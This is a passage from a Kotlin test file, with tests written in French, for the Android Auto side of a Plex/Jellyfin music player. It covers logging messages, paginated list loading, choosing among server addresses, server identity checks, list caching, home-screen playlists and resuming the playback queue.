    assertEquals("Android Auto : liste « album » : 12 éléments en 340 ms", AutoTrace.list("album:4321", 12, 340))
    assertEquals("Android Auto : liste « root » : 4 éléments en 9100 ms", AutoTrace.list("root", 4, 9100))
    // Relue depuis la mémoire : rien au journal.
    assertNull(AutoTrace.list("album:4321", 12, 0, cached = true))
  }

  @Test fun `les adresses sans réponse tiennent en une ligne`() {
    val silent = SilentAddresses()
    assertNull(silent.summary())
    silent.add("enregistrée", 3002)
    assertEquals("Android Auto : 1 adresse sans réponse (enregistrée), en 3002 ms", silent.summary())
    // La ligne écrite, le compte repart de zéro.
    assertNull(silent.summary())
    silent.add("locale", 3540)
    silent.add("enregistrée", 3002)
    silent.add("locale", 4694)
    silent.add("locale", 3290)
    assertEquals("Android Auto : 4 adresses sans réponse (locale × 3, enregistrée), la plus lente en 4694 ms", silent.summary())
    silent.add("relais", 10)
    assertEquals("Android Auto : 1 adresse sans réponse (relais), en 10 ms", silent.summary())
  }

  @Test fun `un échec dit ce qui a échoué, l'erreur, la durée`() {
    assertEquals("✖ Android Auto : pochette : IOException (HTTP 404) après 220 ms", AutoTrace.failed("pochette", java.io.IOException("HTTP 404"), 220))
    assertEquals("✖ Android Auto : file de lecture : IllegalStateException après 5 ms", AutoTrace.failed("file de lecture", IllegalStateException(), 5))
  }
}

/** Listes de la voiture : lues en entier, serveur cherché une fois, gardées quelques minutes. */
class AutoListsTest {
  /** Un serveur de `total` éléments ; note les pages demandées. */
  private class Pages(val total: Int) {
    val asked = mutableListOf<Pair<Int, Int>>()
    val fetch = { start: Int, size: Int ->
      asked += start to size
      (start until minOf(total, start + size)).toList() to total
    }
  }

  @Test fun `une liste de plus d'une page est lue jusqu'au bout`() {
    val p = Pages(1234)
    assertEquals((0 until 1234).toList(), allPages(500, 5000, p.fetch))
    assertEquals(listOf(0 to 500, 500 to 500, 1000 to 500), p.asked)
  }

  @Test fun `une liste d'une page ne demande rien de plus`() {
    val p = Pages(500)
    assertEquals(500, allPages(500, 5000, p.fetch).size)
    assertEquals(listOf(0 to 500), p.asked)
  }

  @Test fun `le plafond arrête la lecture, et la dernière page ne demande que ce qui manque`() {
    val p = Pages(9000)
    assertEquals((0 until 1200).toList(), allPages(500, 1200, p.fetch))
    assertEquals(listOf(0 to 500, 500 to 500, 1000 to 200), p.asked)
    val few = Pages(9000)
    assertEquals(60, allPages(500, 60, few.fetch).size)
    assertEquals(listOf(0 to 60), few.asked)
  }

  @Test fun `une page vide arrête la lecture, même si le serveur annonçait davantage`() {
    var calls = 0
    assertEquals(listOf(1, 2), allPages(500, 5000) { start, _ -> calls++; (if (start == 0) listOf(1, 2) else emptyList()) to 800 })
    assertEquals(2, calls)
  }

  /** Une course à quatre adresses : enregistrée (0), locale (1), distante (2), relais (3). */
  private fun race(): AddressRace = AddressRace().also { r -> repeat(4) { r.add() }; r.close() }

  @Test fun `l'adresse enregistrée qui répond est retenue aussitôt`() {
    val r = AddressRace()
    assertEquals(0, r.add())
    assertNull(r.pick(0))
    r.answer(0, true, 40)
    assertEquals(0, r.pick(40))
  }

  @Test fun `en voiture, l'adresse distante est retenue une demi-seconde après sa réponse, sans attendre celles de la maison`() {
    val r = race()
    r.answer(2, true, 140)
    assertNull(r.pick(140))
    assertEquals(499, r.waitMs(141))
    assertNull(r.pick(639))
    assertEquals(1, r.waitMs(639))
    assertEquals(2, r.pick(640))
    assertEquals(1, r.waitMs(5_000))
  }

  @Test fun `une meilleure adresse qui répond pendant le délai passe devant`() {
    val r = race()
    r.answer(3, true, 100)
    r.answer(2, true, 300)
    assertNull(r.pick(599))
    // Le délai court depuis la première réponse, pas depuis la dernière.
    assertEquals(2, r.pick(600))
    r.answer(1, true, 700)
    assertEquals(1, r.pick(700))
  }

  @Test fun `quand toutes les meilleures ont dit non, celle qui répond est retenue sans délai`() {
    val r = race()
    r.answer(0, false, 10)
    r.answer(1, false, 20)
    assertNull(r.pick(20))
    assertFalse(r.lost)
    assertEquals(1_000, r.waitMs(20))
    r.answer(2, true, 30)
    assertEquals(2, r.pick(30))
  }

  @Test fun `la course n'est perdue que lorsque toutes ont dit non et qu'aucune autre ne viendra`() {
    val r = AddressRace()
    r.add()
    r.answer(0, false, 3_000)
    assertFalse(r.lost)
    val next = r.add()
    assertEquals(1, next)
    r.close()
    assertFalse(r.lost)
    r.answer(1, false, 6_000)
    assertTrue(r.lost)
    assertNull(r.pick(9_000))
    val alone = AddressRace().also { it.add(); it.close() }
    alone.answer(0, true, 5)
    assertFalse(alone.lost)
  }

  @Test fun `une adresse n'est celle du serveur que si elle donne son identifiant`() {
    val identity = """{"MediaContainer":{"size":0,"machineIdentifier":"abc123","version":"1.0"}}"""
    assertTrue(isPlexServer(identity, "abc123"))
    assertFalse(isPlexServer(identity, "autre"))
    assertFalse(isPlexServer(identity, ""))
    assertFalse(isPlexServer("""{"MediaContainer":{}}""", ""))
    assertFalse(isPlexServer("""{"machineIdentifier":"abc123"}""", "abc123"))
    assertFalse(isPlexServer("<html>Portail du Wi-Fi</html>", "abc123"))
  }

  @Test fun `une liste est gardée cinq minutes, pas davantage`() {
    val cache = ListCache<String>()
    assertNull(cache.get("albums", 0))
    cache.put("albums", 1_000, "liste")
    assertEquals("liste", cache.get("albums", 1_000 + 299_999))
    assertNull(cache.get("albums", 1_000 + 300_000))
    assertNull(cache.get("artistes", 2_000))
    cache.put("albums", 400_000, "nouvelle")
    assertEquals("nouvelle", cache.get("albums", 500_000))
    cache.clear()
    assertNull(cache.get("albums", 500_000))
  }
}

/** Accueil de la voiture et reprise du dernier morceau. */
class AutoHomeTest {
  @Test fun `les playlists de l'accueil sont les dernières écoutées, puis les autres dans l'ordre du serveur`() {
    val all = listOf("a" to 0L, "b" to 50L, "c" to 0L, "d" to 90L, "e" to 0L)
    assertEquals(listOf("d", "b", "a"), homePlaylists(all, 3) { it.second }.map { it.first })
    assertEquals(listOf("d", "b", "a", "c", "e"), homePlaylists(all, 9) { it.second }.map { it.first })
    // Avec des dates écrites (Jellyfin) : une playlist jamais écoutée n'en a pas.
    val dated = listOf("a" to "", "b" to "2026-03-01T10:00:00Z", "c" to "2026-11-02T08:00:00Z")
    assertEquals(listOf("c", "b"), homePlaylists(dated, 2) { it.second }.map { it.first })
    assertEquals(3, AUTO_HOME_PLAYLISTS)
  }

  private val tracks = listOf(
    MusicTrack("t1", "Écume", "Les Vagues", "Large", 200_000, "/pochette/1", "/son/1"),
    MusicTrack("t2", "Ressac", "Lou", "Large", 150_000, null, "/son/2"),
  )

  @Test fun `la file gardée se relit telle quelle, pochette absente comprise`() {
    assertEquals(tracks, AutoResume.decode(AutoResume.encode("plex|m1|u1", tracks), "plex|m1|u1"))
  }

  @Test fun `la file gardée ne vaut pas pour un autre serveur, ni vide, ni illisible`() {
    val saved = AutoResume.encode("plex|m1|u1", tracks)
    assertNull(AutoResume.decode(saved, "plex|m2|u1"))
    assertNull(AutoResume.decode(saved, ""))
    assertNull(AutoResume.decode(AutoResume.encode("", tracks), ""))
    assertNull(AutoResume.decode(AutoResume.encode("plex|m1|u1", emptyList()), "plex|m1|u1"))
    assertNull(AutoResume.decode(null, "plex|m1|u1"))
    assertNull(AutoResume.decode("{\"server\":\"plex|m1|u1\",\"tracks\":[{\"id\":\"t1\"}]}", "plex|m1|u1"))
    assertNull(AutoResume.decode("pas du JSON", "plex|m1|u1"))
  }

  @Test fun `le morceau de reprise reste dans la file`() {
    assertEquals(4, AutoResume.index(4, 10))
    assertEquals(9, AutoResume.index(12, 10))
    assertEquals(0, AutoResume.index(-1, 10))
    assertEquals(0, AutoResume.index(3, 1))
  }
}
